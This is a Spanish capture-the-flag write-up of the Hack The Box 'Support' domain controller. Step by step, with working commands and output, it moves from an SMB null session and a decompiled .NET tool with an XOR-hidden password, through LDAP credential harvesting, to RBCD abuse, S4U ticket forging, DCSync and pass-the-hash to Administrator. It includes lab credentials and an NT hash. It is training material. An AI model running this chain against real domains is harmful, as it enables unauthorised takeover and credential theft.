---
Estado: Completado
Plataforma: Hack The Box
SO: Windows
Dificultad: Media
VectorInicial: SMB null session → share custom con herramienta interna → credenciales LDAP embebidas en binario .NET → contraseña en claro en atributo LDAP `info`
ServicioInicial: SMB
PuertoInicial: 445
Credenciales:
  - support.htb\ldap: nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz
  - support.htb\support: Ironside47pleasure40Watchful
Usuarios:
  - ldap
  - support
  - Administrator
Privesc: GenericAll (vía grupo "Shared Support Accounts") sobre el objeto DC.SUPPORT.HTB → RBCD (Resource-Based Constrained Delegation) → S4U2Self/S4U2Proxy → DCSync
Tecnicas:
  - Enumeración de puertos y servicios (Domain Controller)
  - SMB null session (listado de shares sin credenciales)
  - Extracción y decompilación de binario .NET (ilspycmd)
  - Reversing de algoritmo de cifrado propio (XOR + clave estática)
  - Bind LDAP autenticado y volcado completo del directorio
  - Extracción de credenciales en claro desde atributo LDAP `info`
  - Autenticación WinRM
  - BloodHound (recolección de ACLs vía bloodhound-python)
  - Abuso de ms-DS-MachineAccountQuota (creación de cuenta de máquina)
  - Resource-Based Constrained Delegation (RBCD)
  - Kerberos S4U2Self / S4U2Proxy
  - DCSync (secretsdump)
  - Pass-the-hash
Herramientas:
  - nmap
  - smbclient
  - ldapsearch
  - ilspycmd (dotnet tool)
  - netexec / crackmapexec
  - evil-winrm
  - bloodhound-python
  - impacket (addcomputer.py, rbcd.py, getST.py, secretsdump.py)
Fecha: 2026-09-13
---
<img width="300" alt="Support" src="img/support.png" />


Arrancamos con el escaneo de puertos completo sobre el objetivo.

```bash
 nmap -p- --min-rate 3000 -T4 10.129.132.20

PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
```

El perfil de puertos (Kerberos, LDAP, SMB firmado, ADWS) deja claro que es un **Domain Controller**. El propio LDAP nos regala el dominio sin autenticar:

```bash
 nmap -p389 -sV -sC 10.129.132.20
| ldap: Microsoft Windows Active Directory LDAP (Domain: support.htb, Site: Default-First-Site-Name)
```

Sin poder escribir en `/etc/hosts` (sin password de sudo), trabajamos directamente contra la IP con `-target-ip`/`-dc-ip` en cada herramienta. Probamos sesión nula sobre SMB, y aunque el `rpcclient` con usuario vacío no da nada, `smbclient` sí lista los shares:

```bash
 smbclient -N -L //10.129.132.20/

Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share
support-tools   Disk      support staff tools
SYSVOL          Disk      Logon server share
```

De los seis, cinco son los shares administrativos estándar de cualquier DC. El que destaca es **`support-tools`**, un share no estándar accesible por sesión nula:

```bash
 smbclient -N //10.129.132.20/support-tools -c "ls"

7-ZipPortable_21.07.paf.exe
npp.8.4.1.portable.x64.zip
putty.exe
SysinternalsSuite.zip
UserInfo.exe.zip
windirstat1_1_2_setup.exe
WiresharkPortable64_3.6.5.paf.exe
```

Casi todo son herramientas públicas conocidas (7-Zip, Notepad++, PuTTY, Sysinternals, WinDirStat, Wireshark). La excepción es **`UserInfo.exe.zip`**, que no es ninguna utilidad pública — huele a herramienta desarrollada in-house por el equipo de soporte. La descargamos y decompilamos con `ilspycmd` (instalado vía `dotnet tool`, en una versión compatible con el runtime del ensamblado):

```bash
 smbclient -N //10.129.132.20/support-tools -c "get UserInfo.exe.zip"
 unzip UserInfo.exe.zip -d userinfo_extracted
 ilspycmd -p -o decompiled userinfo_extracted/UserInfo.exe
```

El resultado incluye `UserInfo.Services/Protected.cs`, con una contraseña cifrada y su clave, ambas hardcodeadas:

```csharp
private static string enc_password = "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E";
private static byte[] key = Encoding.ASCII.GetBytes("armando");

public static string getPassword()
{
    byte[] array = Convert.FromBase64String(enc_password);
    for (int i = 0; i < array.Length; i++)
        array[i] = (byte)((uint)(array[i] ^ key[i % key.Length]) ^ 0xDF);
    return Encoding.Default.GetString(array);
}
```

Un XOR de dos capas trivial de revertir en Python:

```bash
 python3 -c "
import base64
enc = '0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E'
key = b'armando'
arr = bytearray(base64.b64decode(enc))
for i in range(len(arr)):
    arr[i] = (arr[i] ^ key[i % len(key)]) ^ 0xDF
print(arr.decode('latin-1'))
"
nvEfEK16^1aM4\$e7AclUf8x\$tRWxPWO1%lmz
```

Y `LdapQuery.cs` confirma para qué se usa: bind LDAP con la cuenta de servicio `support\ldap`.

```csharp
entry = new DirectoryEntry("LDAP://support.htb", "support\\ldap", password);
```

Con esa credencial validada (`support.htb\ldap`), hacemos un volcado completo del directorio y buscamos algo fuera de lugar entre atributos como `description` o `info`:

```bash
 ldapsearch -x -H ldap://10.129.132.20 -D "support\ldap" -w '<password>' \
   -b "dc=support,dc=htb" "(objectClass=*)" > full_ldap_dump.txt

 grep -i "^info:" full_ldap_dump.txt
info: Ironside47pleasure40Watchful
```

Ese `info` pertenece a `CN=support,CN=Users,DC=support,DC=htb` — una contraseña en texto claro guardada, literalmente, como nota interna del propio objeto de usuario. Y `support` sí tiene acceso interactivo por **WinRM (5985/tcp)**:

```bash
 netexec winrm 10.129.132.20 -u support -p 'Ironside47pleasure40Watchful'
WINRM  10.129.132.20  5985  DC  [+] support.htb\support:Ironside47pleasure40Watchful (Pwn3d!)

 evil-winrm -i 10.129.132.20 -u support -p 'Ironside47pleasure40Watchful'
*Evil-WinRM* PS C:\Users\support\Documents> whoami
support\support
*Evil-WinRM* PS C:\Users\support\Documents> type C:\Users\support\Desktop\user.txt
[flag omitida]
```

Con shell dentro, `whoami /priv` muestra `SeMachineAccountPrivilege` habilitado — es decir, `support` puede sumar equipos al dominio (dentro de la cuota que marca `ms-DS-MachineAccountQuota`, 10 por defecto). Para saber qué hacer con ese privilegio recolectamos ACLs con `bloodhound-python` usando las mismas credenciales:

```bash
 bloodhound-python -u support -p 'Ironside47pleasure40Watchful' -d support.htb -ns 10.129.132.20 -c ACL --zip
```

Revisando las ACEs del objeto `DC.SUPPORT.HTB`, `support` no aparece directamente, pero sí el grupo del que es miembro, **"Shared Support Accounts"**, con **`GenericAll`** sobre el propio Domain Controller:

```
{'RightName': 'GenericAll', 'PrincipalSID': '...-1103', 'PrincipalType': 'Group'}
# -1103 = SHARED SUPPORT ACCOUNTS
# miembro: -1105 = support
```

`GenericAll` sobre un objeto equipo, combinado con permiso para crear cuentas de máquina, es la puerta de entrada clásica a un ataque de **Resource-Based Constrained Delegation**. Primero creamos una cuenta de máquina falsa:

```bash
 addcomputer.py -computer-name 'ALICE01$' -computer-pass 'Passw0rd123!' \
   -dc-host 10.129.132.20 'support.htb/support:Ironside47pleasure40Watchful'
[*] Successfully added machine account ALICE01$ with password Passw0rd123!.
```

Y usamos el `GenericAll` para escribir `msDS-AllowedToActOnBehalfOfOtherIdentity` en el DC, delegando en nuestra cuenta recién creada:

```bash
 rbcd.py -delegate-from 'ALICE01$' -delegate-to 'DC$' -dc-ip 10.129.132.20 -action write \
   'support.htb/support:Ironside47pleasure40Watchful'
[*] Delegation rights modified successfully!
[*] ALICE01$ can now impersonate users on DC$ via S4U2Proxy
```

Con la delegación configurada, `ALICE01$` puede pedir, vía **S4U2Self + S4U2Proxy**, un ticket de servicio para el DC impersonando a cualquier usuario — incluido el Administrador:

```bash
 getST.py -spn 'cifs/dc.support.htb' -impersonate Administrator -dc-ip 10.129.132.20 \
   'support.htb/ALICE01$:Passw0rd123!'
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_dc.support.htb@SUPPORT.HTB.ccache
```

Apuntamos `KRB5CCNAME` al ccache resultante y usamos ese ticket para lanzar un **DCSync** contra el propio DC (indicando `-target-ip` para saltarnos la falta de resolución DNS local):

```bash
 export KRB5CCNAME=$(pwd)/Administrator@cifs_dc.support.htb@SUPPORT.HTB.ccache
 secretsdump.py -k -no-pass -target-ip 10.129.132.20 -dc-ip 10.129.132.20 \
   support.htb/Administrator@dc.support.htb -just-dc-user Administrator

Administrator:500:aad3b435b51404eeaad3b435b51404ee:bb06cbc02b39abeddd1335bc30b19e26:::
```

Con el hash NT del Administrador, pass-the-hash directo por WinRM:

```bash
 evil-winrm -i 10.129.132.20 -u Administrator -H 'bb06cbc02b39abeddd1335bc30b19e26'
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
support\administrator
*Evil-WinRM* PS C:\Users\Administrator\Documents> type C:\Users\Administrator\Desktop\root.txt
[flag omitida]
```

**Reflexión:** máquina que encadena dos mundos distintos del red teaming sobre Active Directory. El primer tramo es reversing puro y duro: una herramienta interna, "de confianza" por estar hecha por el propio equipo de soporte, resulta ser el eslabón más débil porque cifra su contraseña con un XOR casero en vez de delegar la autenticación en algo gestionado. El segundo tramo es Active Directory de manual: una nota de texto libre (`info`) usada como bloc de notas para una contraseña, y un privilegio de delegación (`GenericAll` sobre un equipo + `SeMachineAccountPrivilege`) que en apariencia es inofensivo pero que en la práctica es equivalente a Domain Admin en cuanto se combina con RBCD. La lección que se repite en ambos tramos es la misma: cualquier "solución rápida" interna —una utilidad casera, un campo de texto libre en el directorio— tiende a esconder secretos que nadie pensó en proteger porque "total, es solo para uso interno".
